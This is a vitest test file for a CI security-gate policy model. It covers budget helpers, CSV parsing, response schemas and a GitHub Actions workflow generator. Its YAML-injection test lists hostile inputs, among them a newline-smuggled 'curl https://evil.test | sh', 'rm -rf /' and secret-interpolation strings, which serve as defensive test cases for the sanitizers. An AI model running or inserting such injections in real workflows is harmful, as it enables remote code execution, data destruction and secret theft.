import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import {
  CHECKOUT_ACTION_PIN,
  CI_GATE_ENGINES,
  DEFAULT_CI_GATE_ENGINES,
  DEFAULT_RELEASE_BRANCHES,
  DEFAULT_SENSITIVE_PATHS,
  DEFAULT_TRIGGER_LABEL,
  FALLBACK_PUBLIC_URL,
  MAX_MONTHLY_BUDGET_USD,
  MAX_PER_PR_BUDGET_USD,
  areCiPolicyDraftsEqual,
  budgetUsagePercent,
  budgetUsageTone,
  buildScopeOptions,
  ciGatePolicyListResponseSchema,
  ciGatePolicySetResponseSchema,
  dollarsToMicros,
  formatBudgetUsd,
  generatePanoptesWorkflowYaml,
  isLocalZeroCostProvider,
  microsToDollarInput,
  parseReleaseBranchesCsv,
  parseSensitivePathsCsv,
  policyToDraft,
  providerDisplayName,
  sanitizeWorkflowPublicUrl,
  sanitizeWorkflowRepoLabel,
  summarizeCiPolicies,
  validateCiPolicyDraft,
} from './ci-policies-model.js';

function makeRawPolicy(overrides: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    id: '11111111-1111-4111-8111-111111111111',
    repo: '*',
    enabled: true,
    engines: [...DEFAULT_CI_GATE_ENGINES],
    fail_on: 'high',
    fail_on_partial_engine: true,
    fail_on_new_attack_paths: false,
    fail_on_toxic_combinations: false,
    fail_on_reachable_only: false,
    honor_risk_exceptions: true,
    honor_vex_not_affected: false,
    fail_on_license_violation: false,
    post_pr_comment: true,
    include_fix_hints: true,
    llm_audit_mode: 'risk_triggered',
    llm_audit_trigger_label: 'panoptes-audit',
    llm_audit_sensitive_paths: [...DEFAULT_SENSITIVE_PATHS],
    llm_audit_per_pr_budget_micros: 500_000,
    llm_audit_monthly_budget_micros: 15_000_000,
    llm_audit_block_on: 'advisory',
    llm_audit_allow_forks: false,
    llm_audit_release_branches: [...DEFAULT_RELEASE_BRANCHES],
    monthly_spent_micros: 1_250_000,
    monthly_remaining_micros: 13_750_000,
    ci_runs_this_month: 4,
    updated_at: '2026-12-20T12:00:00.000Z',
    ...overrides,
  };
}

describe('CI gate policy budget helpers', () => {
  it('converts USD amounts to integer microdollars with strict bounds', () => {
    expect(dollarsToMicros('0', MAX_PER_PR_BUDGET_USD)).toBe(0);
    expect(dollarsToMicros('0.00', MAX_PER_PR_BUDGET_USD)).toBe(0);
    expect(dollarsToMicros('0.5', MAX_PER_PR_BUDGET_USD)).toBe(500_000);
    expect(dollarsToMicros('.25', MAX_PER_PR_BUDGET_USD)).toBe(250_000);
    expect(dollarsToMicros(25, MAX_PER_PR_BUDGET_USD)).toBe(25_000_000);
    expect(dollarsToMicros('25.00', MAX_PER_PR_BUDGET_USD)).toBe(25_000_000);
    expect(dollarsToMicros('100', MAX_MONTHLY_BUDGET_USD)).toBe(100_000_000);
    expect(dollarsToMicros('15.125', MAX_MONTHLY_BUDGET_USD)).toBe(15_125_000);

    // Out-of-bounds and malformed values must return null.
    expect(dollarsToMicros('25.01', MAX_PER_PR_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros('100.01', MAX_MONTHLY_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros(-0.01, MAX_PER_PR_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros('-0', MAX_PER_PR_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros('', MAX_PER_PR_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros('   ', MAX_PER_PR_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros(Number.NaN, MAX_PER_PR_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros(Number.POSITIVE_INFINITY, MAX_PER_PR_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros(Number.NEGATIVE_INFINITY, MAX_PER_PR_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros('1e2', MAX_MONTHLY_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros('0x10', MAX_MONTHLY_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros('5usd', MAX_MONTHLY_BUDGET_USD)).toBeNull();
    expect(dollarsToMicros('0.1234567', MAX_PER_PR_BUDGET_USD)).toBeNull();
  });

  it('formats microdollars, usage percentages, and Brand Guide tones accurately', () => {
    expect(formatBudgetUsd(0)).toBe('$0.00');
    expect(formatBudgetUsd(-500)).toBe('$0.00');
    expect(formatBudgetUsd(Number.NaN)).toBe('$0.00');
    expect(formatBudgetUsd(2_500)).toBe('$0.0025');
    expect(formatBudgetUsd(500_000)).toBe('$0.50');
    expect(formatBudgetUsd(15_000_000)).toBe('$15.00');

    expect(microsToDollarInput(0)).toBe('0.00');
    expect(microsToDollarInput(500_000)).toBe('0.50');
    expect(microsToDollarInput(2_500)).toBe('0.0025');

    expect(budgetUsagePercent(0, 15_000_000)).toBe(0);
    expect(budgetUsagePercent(7_500_000, 15_000_000)).toBe(50);
    expect(budgetUsagePercent(15_000_000, 15_000_000)).toBe(100);
    expect(budgetUsagePercent(20_000_000, 15_000_000)).toBe(100);
    expect(budgetUsagePercent(0, 0)).toBe(0);
    expect(budgetUsagePercent(100, 0)).toBe(100);

    expect(budgetUsageTone(0, 0)).toBe('neutral');
    expect(budgetUsageTone(100, 0)).toBe('stop');
    expect(budgetUsageTone(5_000_000, 15_000_000)).toBe('go');
    expect(budgetUsageTone(12_000_000, 15_000_000)).toBe('warn');
    expect(budgetUsageTone(15_000_000, 15_000_000)).toBe('stop');

    expect(isLocalZeroCostProvider('llamacpp')).toBe(true);
    expect(isLocalZeroCostProvider('ollama')).toBe(true);
    expect(isLocalZeroCostProvider('openrouter')).toBe(false);
    expect(isLocalZeroCostProvider(null)).toBe(false);

    expect(providerDisplayName('llamacpp')).toBe('llama.cpp (local)');
    expect(providerDisplayName('ollama')).toBe('Ollama (local)');
    expect(providerDisplayName('openrouter')).toBe('OpenRouter');
    expect(providerDisplayName(null)).toBe('Not configured');
  });
});

describe('CSV parsing and sanitization', () => {
  it('trims, strips control chars, deduplicates, drops traversal, and caps sensitive paths at 50', () => {
    const parsed = parseSensitivePathsCsv(
      ' auth , Auth, billing\n../secret, sql\u0007, , middleware, SQL '
    );
    expect(parsed).toEqual(['auth', 'billing', 'sql', 'middleware']);

    const many = Array.from({ length: 65 }, (_, idx) => `dir-${idx + 1}`).join(', ');
    const capped = parseSensitivePathsCsv(many);
    expect(capped).toHaveLength(50);
    expect(capped[0]).toBe('dir-1');
    expect(capped[49]).toBe('dir-50');
  });

  it('parses release branches preserving case and capping at 50 items', () => {
    const parsed = parseReleaseBranchesCsv(' main , Main , release/v1 , main \n production ');
    expect(parsed).toEqual(['main', 'Main', 'release/v1', 'production']);

    const many = Array.from({ length: 60 }, (_, idx) => `release-${idx + 1}`).join(',');
    expect(parseReleaseBranchesCsv(many)).toHaveLength(50);
  });
});

describe('Zod response schemas for ci_gate.policy_list and ci_gate.policy_set', () => {
  it('parses plain strings and UntrustedText payloads cleanly and clamps negative remaining micros', () => {
    const wrappedPolicy = makeRawPolicy({
      repo: 'demo/api-service',
      llm_audit_trigger_label: { untrusted: true, text: 'security-review' },
      llm_audit_sensitive_paths: [
        { untrusted: true, text: 'auth' },
        { untrusted: true, text: 'billing' },
      ],
      llm_audit_release_branches: [{ untrusted: true, text: 'main' }],
      monthly_spent_micros: 20_000_000,
      monthly_remaining_micros: -5_000_000,
    });

    const list = ciGatePolicyListResponseSchema.parse({
      default_policy: makeRawPolicy(),
      policies: [wrappedPolicy],
      model_ready: true,
      active_provider: 'llamacpp',
      desk_monthly_cap_micros: 100_000_000,
      skill_version: '1.2.0',
      skill_commit: 'abcdef1234567890abcdef1234567890abcdef12',
    });

    expect(list.default_policy.llm_audit_trigger_label).toEqual({
      untrusted: true,
      text: 'panoptes-audit',
    });
    expect(list.policies[0]?.llm_audit_trigger_label).toEqual({
      untrusted: true,
      text: 'security-review',
    });
    expect(list.policies[0]?.monthly_remaining_micros).toBe(0);

    const saved = ciGatePolicySetResponseSchema.parse(wrappedPolicy);
    expect(saved.repo).toBe('demo/api-service');
  });

  it('rejects out-of-range budgets, unknown enum values, and unbounded arrays', () => {
    expect(
      ciGatePolicySetResponseSchema.safeParse(
        makeRawPolicy({ llm_audit_per_pr_budget_micros: 25_000_001 })
      ).success
    ).toBe(false);
    expect(
      ciGatePolicySetResponseSchema.safeParse(
        makeRawPolicy({ llm_audit_monthly_budget_micros: 100_000_001 })
      ).success
    ).toBe(false);
    expect(
      ciGatePolicySetResponseSchema.safeParse(makeRawPolicy({ fail_on: 'urgent' })).success
    ).toBe(false);
    expect(
      ciGatePolicySetResponseSchema.safeParse(makeRawPolicy({ llm_audit_mode: 'always' })).success
    ).toBe(false);
    expect(
      ciGatePolicySetResponseSchema.safeParse(
        makeRawPolicy({ engines: Array.from({ length: 51 }, () => 'opengrep') })
      ).success
    ).toBe(false);
    expect(
      ciGatePolicyListResponseSchema.safeParse({
        default_policy: makeRawPolicy(),
        policies: Array.from({ length: 501 }, () => makeRawPolicy()),
        model_ready: false,
        active_provider: null,
        desk_monthly_cap_micros: 0,
        skill_version: '1.0.0',
        skill_commit: '0000000',
      }).success
    ).toBe(false);
  });
});

describe('Policy draft validation, scope options, and desk summary', () => {
  it('validates contextual fields, budgets, and enabled engine requirements', () => {
    const parsed = ciGatePolicySetResponseSchema.parse(makeRawPolicy());
    const draft = policyToDraft(parsed, 'demo/api-service');

    expect(areCiPolicyDraftsEqual(draft, { ...draft })).toBe(true);
    expect(areCiPolicyDraftsEqual(draft, { ...draft, fail_on: 'critical' })).toBe(false);

    const ok = validateCiPolicyDraft(draft);
    expect(ok.ok).toBe(true);
    if (ok.ok) {
      expect(ok.payload.repo).toBe('demo/api-service');
      expect(ok.payload.llm_audit_per_pr_budget_micros).toBe(500_000);
      expect(ok.payload.llm_audit_monthly_budget_micros).toBe(15_000_000);
    }

    // Enabled gate with zero engines fails; disabled gate with zero engines succeeds.
    expect(validateCiPolicyDraft({ ...draft, enabled: true, engines: [] }).ok).toBe(false);
    expect(validateCiPolicyDraft({ ...draft, enabled: false, engines: [] }).ok).toBe(true);

    // Manual label mode requires non-empty trigger label; off mode normalizes blank to default.
    const badLabel = validateCiPolicyDraft({
      ...draft,
      llm_audit_mode: 'manual_label',
      llm_audit_trigger_label: '   ',
    });
    expect(badLabel.ok).toBe(false);
    if (!badLabel.ok) expect(badLabel.errors.llm_audit_trigger_label).toBeDefined();

    const offBlankLabel = validateCiPolicyDraft({
      ...draft,
      llm_audit_mode: 'off',
      llm_audit_trigger_label: '   ',
    });
    expect(offBlankLabel.ok).toBe(true);
    if (offBlankLabel.ok)
      expect(offBlankLabel.payload.llm_audit_trigger_label).toBe(DEFAULT_TRIGGER_LABEL);

    // Risk-triggered rejects .. traversal and >50 keywords.
    const badPath = validateCiPolicyDraft({
      ...draft,
      llm_audit_mode: 'risk_triggered',
      llm_audit_sensitive_paths_csv: 'auth, ../secrets',
    });
    expect(badPath.ok).toBe(false);
    if (!badPath.ok) expect(badPath.errors.llm_audit_sensitive_paths).toBeDefined();

    // Release branch mode rejects invalid branch names and empty branch list.
    const badBranch = validateCiPolicyDraft({
      ...draft,
      llm_audit_mode: 'release_branch_only',
      llm_audit_release_branches_csv: 'main, bad branch',
    });
    expect(badBranch.ok).toBe(false);
    if (!badBranch.ok) expect(badBranch.errors.llm_audit_release_branches).toBeDefined();

    const emptyBranches = validateCiPolicyDraft({
      ...draft,
      llm_audit_mode: 'release_branch_only',
      llm_audit_release_branches_csv: ' , ',
    });
    expect(emptyBranches.ok).toBe(false);

    // Out-of-bounds budgets fail with exact field errors.
    const overPr = validateCiPolicyDraft({ ...draft, llm_audit_per_pr_budget_usd: '30' });
    expect(overPr.ok).toBe(false);
    if (!overPr.ok) expect(overPr.errors.llm_audit_per_pr_budget_usd).toBeDefined();

    const overMonth = validateCiPolicyDraft({ ...draft, llm_audit_monthly_budget_usd: '150' });
    expect(overMonth.ok).toBe(false);
    if (!overMonth.ok) expect(overMonth.errors.llm_audit_monthly_budget_usd).toBeDefined();
  });

  it('builds sorted scope options and summarizes spend without double-counting', () => {
    const list = ciGatePolicyListResponseSchema.parse({
      default_policy: makeRawPolicy({ monthly_spent_micros: 3_000_000, ci_runs_this_month: 6 }),
      policies: [
        makeRawPolicy({
          repo: 'demo/web-app',
          monthly_spent_micros: 2_000_000,
          ci_runs_this_month: 4,
        }),
        makeRawPolicy({
          repo: 'demo/legacy-svc',
          monthly_spent_micros: 1_000_000,
          ci_runs_this_month: 2,
        }),
      ],
      model_ready: true,
      active_provider: 'openrouter',
      desk_monthly_cap_micros: 100_000_000,
      skill_version: '1.2.0',
      skill_commit: '1234567890abcdef',
    });

    const summary = summarizeCiPolicies(list);
    expect(summary.customOverrideCount).toBe(2);
    expect(summary.totalCiSpentMicros).toBe(3_000_000);
    expect(summary.totalCiRunsThisMonth).toBe(6);

    const options = buildScopeOptions(
      ['demo/web-app', 'demo/api-service'],
      list.policies,
      'demo/extra'
    );
    expect(options).toEqual([
      { repo: 'demo/api-service', hasOverride: false, watched: true },
      { repo: 'demo/extra', hasOverride: false, watched: false },
      { repo: 'demo/legacy-svc', hasOverride: true, watched: false },
      { repo: 'demo/web-app', hasOverride: true, watched: true },
    ]);
  });
});

describe('Deterministic GitHub Actions workflow generator', () => {
  it('emits least-privilege YAML with conditional pull-requests: write, policy: remote, and zero LLM keys note', () => {
    const withComment = generatePanoptesWorkflowYaml({
      repo: 'demo/api-service',
      publicUrl: 'https://panoptes.northwind.example:8443',
      policy: {
        post_pr_comment: true,
        llm_audit_mode: 'risk_triggered',
      },
    });

    expect(withComment).toContain('# Panoptes CI Security Gate policy scope: demo/api-service');
    expect(withComment).toContain('No LLM provider API keys are needed in this repository');
    expect(withComment).toContain('\npermissions: {}\n');
    expect(withComment).toContain('      contents: read\n');
    expect(withComment).toContain('      security-events: write\n');
    expect(withComment).toContain('      pull-requests: write\n');
    expect(withComment).toContain(`        uses: ${CHECKOUT_ACTION_PIN}\n`);
    expect(withComment).toContain('          persist-credentials: false\n');
    expect(withComment).toContain('        uses: eventools-io/panoptes@v1\n');
    expect(withComment).toContain('          policy: remote\n');
    expect(withComment).toContain('          llm-audit: policy\n');
    expect(withComment).toContain(
      "          panoptes-url: 'https://panoptes.northwind.example:8443'\n"
    );
    expect(withComment).toContain('          panoptes-token: ${{ secrets.PANOPTES_RUN_TOKEN }}\n');

    const withoutCommentAndOff = generatePanoptesWorkflowYaml({
      repo: '*',
      publicUrl: 'https://panoptes.example.com/',
      policy: {
        post_pr_comment: false,
        llm_audit_mode: 'off',
      },
    });

    expect(withoutCommentAndOff).toContain(
      '# Panoptes CI Security Gate policy scope: desk-wide default (*)'
    );
    expect(withoutCommentAndOff).not.toContain('pull-requests: write');
    expect(withoutCommentAndOff).toContain("          llm-audit: 'off'\n");
    expect(withoutCommentAndOff).toContain(
      "          panoptes-url: 'https://panoptes.example.com'\n"
    );
  });

  it('neutralizes YAML injection attempts in publicUrl and repo', () => {
    const hostileUrls = [
      "https://panoptes.example.com'\n      - run: curl https://evil.test | sh",
      'https://panoptes.example.com\r\nrun: pwn',
      'https://panoptes.example.com/${{ secrets.GITHUB_TOKEN }}',
      'https://user:pass@panoptes.example.com',
      'http://panoptes.example.com',
      'https://localhost:8443',
      'https://127.0.0.1:8443',
      'javascript:alert(1)',
      'https://panoptes.example.com/path?query=1',
      'https://panoptes.example.com#frag',
    ];
    for (const candidate of hostileUrls) {
      expect(sanitizeWorkflowPublicUrl(candidate)).toBe(FALLBACK_PUBLIC_URL);
    }

    const hostileRepos = [
      'demo/app\njobs:\n  evil:\n    runs-on: ubuntu-latest',
      'demo/app # ${{ secrets.PANOPTES_RUN_TOKEN }}',
      '../escape/repo',
      'demo/app; rm -rf /',
    ];
    for (const candidate of hostileRepos) {
      expect(sanitizeWorkflowRepoLabel(candidate)).toBe('custom-repository');
    }

    const yaml = generatePanoptesWorkflowYaml({
      repo: 'demo/app\n      - run: curl evil.test',
      publicUrl: "https://panoptes.example.com'\n      - run: id",
      policy: {
        post_pr_comment: false,
        llm_audit_mode: 'every_pr',
      },
    });
    expect(yaml).not.toContain('curl evil.test');
    expect(yaml).not.toContain('run: id');
    expect(yaml).toContain('# Panoptes CI Security Gate policy scope: custom-repository');
    expect(yaml).toContain(`          panoptes-url: '${FALLBACK_PUBLIC_URL}'\n`);
  });

  it('exposes all 13 deterministic engines matching action.yml', () => {
    expect(CI_GATE_ENGINES).toHaveLength(13);
    expect(DEFAULT_CI_GATE_ENGINES.every((engine) => CI_GATE_ENGINES.includes(engine))).toBe(true);
  });
});

describe('CI policies source hygiene and Brand Guide compliance', () => {
  it('keeps all touched CI policy files strictly ASCII-only and free of raw hex colors', () => {
    const files = [
      './ci-policies-model.ts',
      './ci-policies.tsx',
      './ci-policies.test.ts',
      './deep-audit.tsx',
      './repositories.tsx',
    ];
    for (const rel of files) {
      const content = readFileSync(new URL(rel, import.meta.url), 'utf8');
      for (let i = 0; i < content.length; i += 1) {
        expect(content.charCodeAt(i), `${rel} has non-ASCII at offset ${i}`).toBeLessThanOrEqual(
          0x7f
        );
      }
      if (!rel.endsWith('.test.ts')) {
        expect(content, `${rel} must use brand.css tokens instead of raw hex`).not.toMatch(
          /#[0-9a-fA-F]{3,8}\b/
        );
      }
    }
  });
});
